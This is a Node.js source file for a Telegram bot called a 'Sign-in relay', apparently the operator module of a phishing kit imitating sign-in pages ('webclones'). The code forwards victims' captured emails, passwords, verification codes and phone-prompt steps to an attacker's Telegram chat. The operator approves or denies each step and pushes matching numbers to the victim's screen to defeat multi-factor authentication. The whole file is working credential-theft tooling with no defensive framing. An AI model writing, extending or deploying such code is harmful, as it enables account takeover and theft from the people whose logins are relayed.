'use strict';

const entries = require('./entries');

const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT = process.env.TELEGRAM_CHAT_ID;
const SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || '';
const PUBLIC = process.env.PUBLIC_URL || process.env.RENDER_EXTERNAL_URL || '';
const API = TOKEN ? `https://api.telegram.org/bot${TOKEN}` : null;

let offset = 0;
let running = false;

const enabled = () => Boolean(API);
const esc = (s) =>
  String(s ?? '').replace(/[&<>]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]));

async function call(method, body) {
  try {
    const res = await fetch(`${API}/${method}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });
    const json = await res.json();
    if (!json.ok && json.description) console.error(`[telegram] ${method}: ${json.description}`);
    return json;
  } catch (err) {
    console.error(`[telegram] ${method} failed:`, err.message);
    return { ok: false };
  }
}

const LABELS = { email: 'Email', password: 'Password', code: 'Verification code', device: 'Phone prompt', choice: 'Method choice' };
const label = (rec) => LABELS[rec.step] || rec.step;

const body = (rec) => {
  if (rec.step === 'code') return rec.value || '(resend)';
  if (rec.step === 'device') return '(phone prompt)';
  if (rec.step === 'choice') return `option ${rec.value}`;
  return rec.value || '';
};

const buttons = (id) => ({
  inline_keyboard: [[
    { text: 'Approve', callback_data: `ok:${id}` },
    { text: 'Deny', callback_data: `no:${id}` },
  ]],
});

async function notify(rec) {
  if (!enabled() || !CHAT) return;
  const hint = rec.step === 'device' ? '\n\nSend /num 42 first if you want digits on their screen.' : '';
  await call('sendMessage', {
    chat_id: CHAT,
    parse_mode: 'HTML',
    text: `<b>${esc(label(rec))}</b>\n<code>${esc(body(rec))}</code>${hint}\n\nApprove or deny below.`,
    reply_markup: buttons(rec.id),
  });
}

async function handleUpdate(u) {
  if (u.callback_query) {
    const data = String(u.callback_query.data || '');
    const chatId = u.callback_query.message.chat.id;
    await call('answerCallbackQuery', { callback_query_id: u.callback_query.id });
    if (String(chatId) !== String(CHAT)) return;

    if (data.startsWith('ok:') || data.startsWith('no:')) {
      const [verb, id] = data.split(':');
      const status = verb === 'ok' ? 'approved' : 'denied';
      const rec = await entries.decide(id, status);
      if (rec) {
        await call('editMessageText', {
          chat_id: chatId,
          message_id: u.callback_query.message.message_id,
          parse_mode: 'HTML',
          text: `${status === 'approved' ? '\u2705' : '\u274C'} <b>${esc(label(rec))}</b>\n<code>${esc(body(rec))}</code>`,
        });
      }
      return;
    }

    if (data === 'menu:pending') {
      const open = await entries.listOpen();
      if (!open.length) return call('sendMessage', { chat_id: chatId, text: 'Nothing is waiting.' });
      for (const r of open) {
        await call('sendMessage', {
          chat_id: chatId,
          parse_mode: 'HTML',
          text: `<b>${esc(label(r))}</b>\n<code>${esc(body(r))}</code>`,
          reply_markup: buttons(r.id),
        });
      }
      return;
    }

    if (data === 'menu:num') {
      return call('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text: 'Send <code>/num 42</code> with the digits you want on the screen.',
      });
    }
    return;
  }

  const msg = u.message;
  const text = (msg?.text || '').trim();
  const chatId = msg?.chat?.id;
  if (!chatId) return;

  if (text === '/start' || text === '/menu') {
    return call('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text: `<b>Sign-in relay</b>\nQueue: ${(await entries.listOpen()).length}\nChat: <code>${chatId}</code>`,
      reply_markup: {
        inline_keyboard: [
          [{ text: 'Waiting', callback_data: 'menu:pending' }, { text: 'Set number', callback_data: 'menu:num' }],
          [{ text: 'Open panel', url: `${PUBLIC || 'https://webclones.onrender.com'}/admin` }],
        ],
      },
    });
  }

  if (text === '/id') return call('sendMessage', { chat_id: chatId, text: `Chat id: ${chatId}` });

  if (text.startsWith('/num')) {
    const value = text.split(/\s+/)[1];
    if (!value) return call('sendMessage', { chat_id: chatId, text: 'Usage: /num 42' });
    const target =
      (await entries.newestOpen('code')) || (await entries.newestOpen('device')) || (await entries.newestOpen());
    if (!target) return call('sendMessage', { chat_id: chatId, text: 'Nothing is waiting.' });
    await entries.setNumber(target.id, value);
    return call('sendMessage', { chat_id: chatId, text: `Number ${value} sent to the screen.` });
  }

  if (text === '/pending') {
    const open = await entries.listOpen();
    if (!open.length) return call('sendMessage', { chat_id: chatId, text: 'Nothing is waiting.' });
    return call('sendMessage', { chat_id: chatId, text: open.map((r) => `${r.step}: ${body(r)}`).join('\n') });
  }
}

const secret = () => SECRET;

async function setWebhook() {
  if (!enabled() || !PUBLIC || !SECRET) return false;
  const url = `${PUBLIC.replace(/\/$/, '')}/tg/${SECRET}`;
  const res = await call('setWebhook', {
    url, secret_token: SECRET,
    allowed_updates: ['message', 'callback_query'],
    drop_pending_updates: true,
  });
  if (res.ok) console.log(`[telegram] webhook ${url}`);
  return Boolean(res.ok);
}

async function loop() {
  if (!enabled() || running) return;
  running = true;
  while (running) {
    const res = await call('getUpdates', { offset, timeout: 25, allowed_updates: ['message', 'callback_query'] });
    if (!res.ok) {
      await new Promise((r) => setTimeout(r, res.description?.includes('Conflict') ? 5000 : 3000));
      continue;
    }
    for (const u of res.result || []) {
      offset = u.update_id + 1;
      await handleUpdate(u);
    }
  }
}

async function start() {
  if (!enabled()) {
    console.log('[telegram] disabled — set TELEGRAM_BOT_TOKEN');
    return;
  }
  await call('setMyCommands', {
    commands: [
      { command: 'start', description: 'Menu' },
      { command: 'pending', description: 'List waiting requests' },
      { command: 'num', description: 'Set the push number' },
      { command: 'id', description: 'Show this chat id' },
    ],
  });
  if (await setWebhook()) return;
  console.log('[telegram] polling');
  await call('deleteWebhook', { drop_pending_updates: true });
  loop();
}

const stop = () => { running = false; };

async function health() {
  if (!enabled()) return { ok: false, detail: 'no token' };
  const me = await call('getMe', {});
  return { ok: Boolean(me.ok), detail: me.ok ? me.result.username : me.description || 'error' };
}

module.exports = { start, stop, notify, enabled, handleUpdate, secret, health };
